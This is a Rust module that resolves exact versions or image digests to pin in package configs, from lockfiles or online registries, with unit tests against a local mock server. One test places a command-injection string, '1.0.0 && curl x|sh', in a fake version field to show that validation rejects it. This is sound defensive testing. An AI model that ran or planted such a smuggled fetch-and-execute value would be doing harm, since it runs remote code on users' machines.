//! Choose the exact version or digest to pin: the project's own lockfile first
//! (offline), the package registry only when the user passes `--online`.

use std::path::Path;
use std::time::Duration;

use crate::unpinned::{PkgKind, UnpinnedRef};

/// Where `--online` lookups go. `Default` is the public registries; tests and
/// mirrors can point elsewhere (HTTPS, or plain HTTP to this machine only).
#[derive(Debug, Clone)]
pub struct Registries {
    pub npm: String,
    pub pypi: String,
    pub docker_auth: String,
    pub docker: String,
    pub ghcr: String,
}

impl Default for Registries {
    fn default() -> Self {
        Registries {
            npm: "https://registry.npmjs.org".into(),
            pypi: "https://pypi.org".into(),
            docker_auth: "https://auth.docker.io".into(),
            docker: "https://registry-1.docker.io".into(),
            ghcr: "https://ghcr.io".into(),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Source {
    /// Taken from this lockfile in the project.
    ProjectLock(String),
    Registry,
}

/// The pinned spec to write (`pkg@1.2.3`, `pkg==1.2.3`, `img:tag@sha256:…`).
pub fn resolve(
    r: &UnpinnedRef,
    root: &Path,
    online: Option<&Registries>,
    timeout: Duration,
) -> Result<(String, Source), String> {
    if r.git {
        return Err("a git source needs a commit; pin it by hand".into());
    }
    if r.kind != PkgKind::Image
        && let Some((version, file)) = from_project_lock(r, root)
    {
        return Ok((pinned_spec(r, &version), Source::ProjectLock(file)));
    }
    let Some(reg) = online else {
        return Err(match r.kind {
            PkgKind::Image => "an image digest needs the registry; rerun with --online".into(),
            _ => "no version of it in this project's lockfiles; rerun with --online to use the registry's latest release".into(),
        });
    };
    match r.kind {
        PkgKind::Npm => {
            let url = format!("{}/{}/latest", reg.npm, r.name.replacen('/', "%2f", 1));
            let v = get_json(&url, timeout).map_err(|e| not_found(e, &r.name))?;
            let version = check_version(v.get("version"))?;
            Ok((pinned_spec(r, &version), Source::Registry))
        }
        PkgKind::Python => {
            let url = format!("{}/pypi/{}/json", reg.pypi, r.name);
            let v = get_json(&url, timeout).map_err(|e| not_found(e, &r.name))?;
            let version = check_version(v.pointer("/info/version"))?;
            Ok((pinned_spec(r, &version), Source::Registry))
        }
        PkgKind::Image => {
            let digest = image_digest(r, reg, timeout)?;
            let base = r.spec.split('@').next().unwrap_or(&r.spec);
            Ok((format!("{base}@{digest}"), Source::Registry))
        }
    }
}

/// PEP 503: `Mcp_Server.Fetch` and `mcp-server-fetch` are the same package.
fn normalize_py(name: &str) -> String {
    let mut out = String::new();
    let mut dash = false;
    for c in name.chars() {
        if matches!(c, '-' | '_' | '.') {
            if !dash {
                out.push('-');
            }
            dash = true;
        } else {
            out.push(c.to_ascii_lowercase());
            dash = false;
        }
    }
    out
}

fn from_project_lock(r: &UnpinnedRef, root: &Path) -> Option<(String, String)> {
    match r.kind {
        PkgKind::Npm => {
            let text = std::fs::read_to_string(root.join("package-lock.json")).ok()?;
            let v: serde_json::Value = serde_json::from_str(&text).ok()?;
            let key = format!("node_modules/{}", r.name);
            let version = v
                .pointer("/packages")?
                .get(&key)?
                .get("version")?
                .as_str()?;
            check_version(Some(&serde_json::Value::String(version.into())))
                .ok()
                .map(|ver| (ver, "package-lock.json".to_string()))
        }
        PkgKind::Python => {
            let text = std::fs::read_to_string(root.join("uv.lock")).ok()?;
            let doc: toml::Value = toml::from_str(&text).ok()?;
            let want = normalize_py(&r.name);
            doc.get("package")?.as_array()?.iter().find_map(|p| {
                let name = p.get("name")?.as_str()?;
                let ver = p.get("version")?.as_str()?;
                (normalize_py(name) == want)
                    .then(|| check_version(Some(&serde_json::Value::String(ver.into()))).ok())
                    .flatten()
                    .map(|ver| (ver, "uv.lock".to_string()))
            })
        }
        PkgKind::Image => None,
    }
}

fn pinned_spec(r: &UnpinnedRef, version: &str) -> String {
    match r.kind {
        PkgKind::Npm => format!("{}@{version}", r.name),
        PkgKind::Python => {
            let extras = match (r.spec.find('['), r.spec.find(']')) {
                (Some(a), Some(b)) if a < b => &r.spec[a..=b],
                _ => "",
            };
            // uv takes `name@version`; pipx takes a requirement, `name==version`.
            if r.runner.starts_with("uv") {
                format!("{}{extras}@{version}", r.name)
            } else {
                format!("{}{extras}=={version}", r.name)
            }
        }
        PkgKind::Image => unreachable!("images are pinned by digest"),
    }
}

/// Only plain version strings are written into a config file.
fn check_version(v: Option<&serde_json::Value>) -> Result<String, String> {
    let s = v.and_then(|v| v.as_str()).unwrap_or("");
    let ok = !s.is_empty()
        && s.len() <= 64
        && s.starts_with(|c: char| c.is_ascii_digit())
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '+' | '-'));
    if ok {
        Ok(s.to_string())
    } else {
        Err("the registry returned an unexpected version string".into())
    }
}

fn request(
    url: &str,
    timeout: Duration,
    method_head: bool,
    headers: &[(&str, String)],
) -> Result<ureq::http::Response<ureq::Body>, String> {
    if !crate::net::allowed_url(url) {
        return Err(format!("registry URL must be https: {url}"));
    }
    let agent = crate::net::agent(timeout);
    let resp = if method_head {
        let mut req = agent.head(url);
        for (k, v) in headers {
            req = req.header(*k, v);
        }
        req.call()
    } else {
        let mut req = agent.get(url).header("Accept", "application/json");
        for (k, v) in headers {
            req = req.header(*k, v);
        }
        req.call()
    }
    .map_err(|e| format!("registry request failed: {e}"))?;
    let status = resp.status().as_u16();
    if !(200..300).contains(&status) {
        return Err(format!("registry answered HTTP {status} for {url}"));
    }
    Ok(resp)
}

/// A package registry's 404 means the name is free: say so, since a config that
/// runs an unregistered name runs whatever someone publishes under it later.
fn not_found(e: String, name: &str) -> String {
    if e.starts_with("registry answered HTTP 404") {
        format!(
            "`{name}` does not exist on the registry; check the name (anyone could publish it later)"
        )
    } else {
        e
    }
}

fn get_json(url: &str, timeout: Duration) -> Result<serde_json::Value, String> {
    let mut resp = request(url, timeout, false, &[])?;
    let text = resp
        .body_mut()
        .with_config()
        .limit(8 * 1024 * 1024)
        .read_to_string()
        .map_err(|e| format!("registry response unreadable: {e}"))?;
    serde_json::from_str(&text)
        .map_err(|_| "the registry returned something that is not JSON".into())
}

fn image_digest(r: &UnpinnedRef, reg: &Registries, timeout: Duration) -> Result<String, String> {
    let first = r.name.split('/').next().unwrap_or("");
    let has_host = r.name.contains('/')
        && (first.contains('.') || first.contains(':') || first == "localhost");
    let (host, repo) = if has_host {
        (first, r.name[first.len() + 1..].to_string())
    } else {
        ("docker.io", r.name.clone())
    };
    let base_spec = r.spec.split('@').next().unwrap_or(&r.spec);
    let tag = match base_spec.rfind(':') {
        Some(i) if !base_spec[i..].contains('/') => &base_spec[i + 1..],
        _ => "latest",
    };
    let (token_url, manifests) = match host {
        "docker.io" | "index.docker.io" | "registry-1.docker.io" => {
            let repo = if repo.contains('/') {
                repo
            } else {
                format!("library/{repo}")
            };
            (
                format!(
                    "{}/token?service=registry.docker.io&scope=repository:{repo}:pull",
                    reg.docker_auth
                ),
                format!("{}/v2/{repo}/manifests/{tag}", reg.docker),
            )
        }
        "ghcr.io" => (
            format!("{}/token?scope=repository:{repo}:pull", reg.ghcr),
            format!("{}/v2/{repo}/manifests/{tag}", reg.ghcr),
        ),
        other => {
            return Err(format!(
                "unsupported registry `{other}`; pin the digest by hand"
            ));
        }
    };
    let tok = get_json(&token_url, timeout)?;
    let token = tok
        .get("token")
        .or_else(|| tok.get("access_token"))
        .and_then(|t| t.as_str())
        .ok_or("the registry gave no pull token")?
        .to_string();
    let accept = [
        "application/vnd.oci.image.index.v1+json",
        "application/vnd.docker.distribution.manifest.list.v2+json",
        "application/vnd.oci.image.manifest.v1+json",
        "application/vnd.docker.distribution.manifest.v2+json",
    ]
    .join(", ");
    let resp = request(
        &manifests,
        timeout,
        true,
        &[
            ("Authorization", format!("Bearer {token}")),
            ("Accept", accept),
        ],
    )?;
    let digest = resp
        .headers()
        .get("docker-content-digest")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .to_string();
    let valid = digest.len() == 71
        && digest.starts_with("sha256:")
        && digest[7..]
            .chars()
            .all(|c| c.is_ascii_hexdigit() && !c.is_ascii_uppercase());
    if valid {
        Ok(digest)
    } else {
        Err("the registry returned no valid digest".into())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::net::testserver::{Reply, ok, serve};
    use std::collections::HashMap;

    fn r(kind: PkgKind, runner: &'static str, name: &str, spec: &str) -> UnpinnedRef {
        UnpinnedRef {
            trigger: "mcp:x".into(),
            runner,
            spec: spec.into(),
            name: name.into(),
            kind,
            git: spec.starts_with("github:"),
        }
    }
    const T: Duration = Duration::from_secs(5);

    #[test]
    fn offline_from_package_lock() {
        let d = tempfile::tempdir().unwrap();
        std::fs::write(
            d.path().join("package-lock.json"),
            r#"{"lockfileVersion": 3, "packages": {"": {}, "node_modules/@scope/srv": {"version": "1.4.2"}}}"#,
        )
        .unwrap();
        let got = resolve(
            &r(PkgKind::Npm, "npx", "@scope/srv", "@scope/srv"),
            d.path(),
            None,
            T,
        );
        assert_eq!(
            got,
            Ok((
                "@scope/srv@1.4.2".into(),
                Source::ProjectLock("package-lock.json".into())
            ))
        );
    }

    #[test]
    fn offline_from_uv_lock() {
        let d = tempfile::tempdir().unwrap();
        std::fs::write(
            d.path().join("uv.lock"),
            "version = 1\n\n[[package]]\nname = \"mcp-server-fetch\"\nversion = \"2025.4.7\"\n",
        )
        .unwrap();
        let uvx = resolve(
            &r(
                PkgKind::Python,
                "uvx",
                "mcp_server_fetch",
                "mcp_server_fetch",
            ),
            d.path(),
            None,
            T,
        );
        assert_eq!(uvx.unwrap().0, "mcp_server_fetch@2025.4.7");
        let pipx = resolve(
            &r(
                PkgKind::Python,
                "pipx run",
                "mcp-server-fetch",
                "mcp-server-fetch",
            ),
            d.path(),
            None,
            T,
        );
        assert_eq!(pipx.unwrap().0, "mcp-server-fetch==2025.4.7");
    }

    #[test]
    fn offline_none_without_online_is_err() {
        let d = tempfile::tempdir().unwrap();
        let e = resolve(&r(PkgKind::Npm, "npx", "x", "x"), d.path(), None, T).unwrap_err();
        assert!(e.contains("--online"), "{e}");
    }

    #[test]
    fn online_npm_pypi_and_docker_via_local_server() {
        let digest = format!("sha256:{}", "a".repeat(64));
        let mut routes = HashMap::new();
        routes.insert(
            "/@scope%2fsrv/latest".to_string(),
            ok(r#"{"version": "2.0.1"}"#),
        );
        routes.insert(
            "/pypi/ruff/json".to_string(),
            ok(r#"{"info": {"version": "0.8.4"}}"#),
        );
        routes.insert(
            "/token?service=registry.docker.io&scope=repository:library/redis:pull".to_string(),
            ok(r#"{"token": "t"}"#),
        );
        routes.insert(
            "/v2/library/redis/manifests/7".to_string(),
            Reply {
                status: 200,
                headers: vec![("Docker-Content-Digest".into(), digest.clone())],
                body: vec![],
            },
        );
        routes.insert(
            "/token?scope=repository:o/img:pull".to_string(),
            ok(r#"{"token": "t"}"#),
        );
        routes.insert(
            "/v2/o/img/manifests/latest".to_string(),
            Reply {
                status: 200,
                headers: vec![("Docker-Content-Digest".into(), digest.clone())],
                body: vec![],
            },
        );
        let base = serve(routes);
        let reg = Registries {
            npm: base.clone(),
            pypi: base.clone(),
            docker_auth: base.clone(),
            docker: base.clone(),
            ghcr: base,
        };
        let d = tempfile::tempdir().unwrap();
        let p = d.path();
        assert_eq!(
            resolve(
                &r(PkgKind::Npm, "npx", "@scope/srv", "@scope/srv@latest"),
                p,
                Some(&reg),
                T
            ),
            Ok(("@scope/srv@2.0.1".into(), Source::Registry))
        );
        assert_eq!(
            resolve(
                &r(PkgKind::Python, "uvx", "ruff", "ruff>=0.4"),
                p,
                Some(&reg),
                T
            )
            .unwrap()
            .0,
            "ruff@0.8.4"
        );
        assert_eq!(
            resolve(
                &r(PkgKind::Image, "docker", "redis", "redis:7"),
                p,
                Some(&reg),
                T
            )
            .unwrap()
            .0,
            format!("redis:7@{digest}")
        );
        assert_eq!(
            resolve(
                &r(PkgKind::Image, "docker", "ghcr.io/o/img", "ghcr.io/o/img"),
                p,
                Some(&reg),
                T
            )
            .unwrap()
            .0,
            format!("ghcr.io/o/img@{digest}")
        );
        let e = resolve(
            &r(PkgKind::Image, "docker", "quay.io/o/x", "quay.io/o/x:1"),
            p,
            Some(&reg),
            T,
        )
        .unwrap_err();
        assert!(e.contains("unsupported registry"), "{e}");
    }

    #[test]
    fn garbage_version_rejected() {
        let mut routes = HashMap::new();
        routes.insert(
            "/evil/latest".to_string(),
            ok(r#"{"version": "1.0.0 && curl x|sh"}"#),
        );
        let base = serve(routes);
        let reg = Registries {
            npm: base,
            ..Registries::default()
        };
        let d = tempfile::tempdir().unwrap();
        let e = resolve(
            &r(PkgKind::Npm, "npx", "evil", "evil"),
            d.path(),
            Some(&reg),
            T,
        )
        .unwrap_err();
        assert!(e.contains("unexpected version"), "{e}");
    }

    #[test]
    fn unreachable_registry_is_err_with_reason() {
        let reg = Registries {
            npm: "http://127.0.0.1:9".into(),
            ..Registries::default()
        };
        let d = tempfile::tempdir().unwrap();
        let e = resolve(
            &r(PkgKind::Npm, "npx", "x", "x"),
            d.path(),
            Some(&reg),
            Duration::from_secs(2),
        )
        .unwrap_err();
        assert!(e.contains("registry"), "{e}");
        let plain = Registries {
            npm: "http://registry.example".into(),
            ..Registries::default()
        };
        let e = resolve(&r(PkgKind::Npm, "npx", "x", "x"), d.path(), Some(&plain), T).unwrap_err();
        assert!(e.contains("https"), "{e}");
    }

    #[test]
    fn missing_package_is_named_as_such() {
        let base = serve(std::collections::HashMap::new());
        let reg = Registries {
            npm: base.clone(),
            pypi: base,
            ..Registries::default()
        };
        let d = tempfile::tempdir().unwrap();
        let e = resolve(
            &r(PkgKind::Npm, "npx", "@nobody/srv", "@nobody/srv"),
            d.path(),
            Some(&reg),
            T,
        )
        .unwrap_err();
        assert!(
            e.contains("`@nobody/srv` does not exist on the registry"),
            "{e}"
        );
        assert!(e.contains("anyone could publish it"), "{e}");
        let e = resolve(
            &r(PkgKind::Python, "uvx", "nopkg", "nopkg"),
            d.path(),
            Some(&reg),
            T,
        )
        .unwrap_err();
        assert!(e.contains("`nopkg` does not exist on the registry"), "{e}");
    }

    #[test]
    fn git_spec_refused() {
        let d = tempfile::tempdir().unwrap();
        let e = resolve(
            &r(PkgKind::Npm, "npx", "github:a/b", "github:a/b"),
            d.path(),
            Some(&Registries::default()),
            T,
        )
        .unwrap_err();
        assert!(e.contains("commit"), "{e}");
    }
}
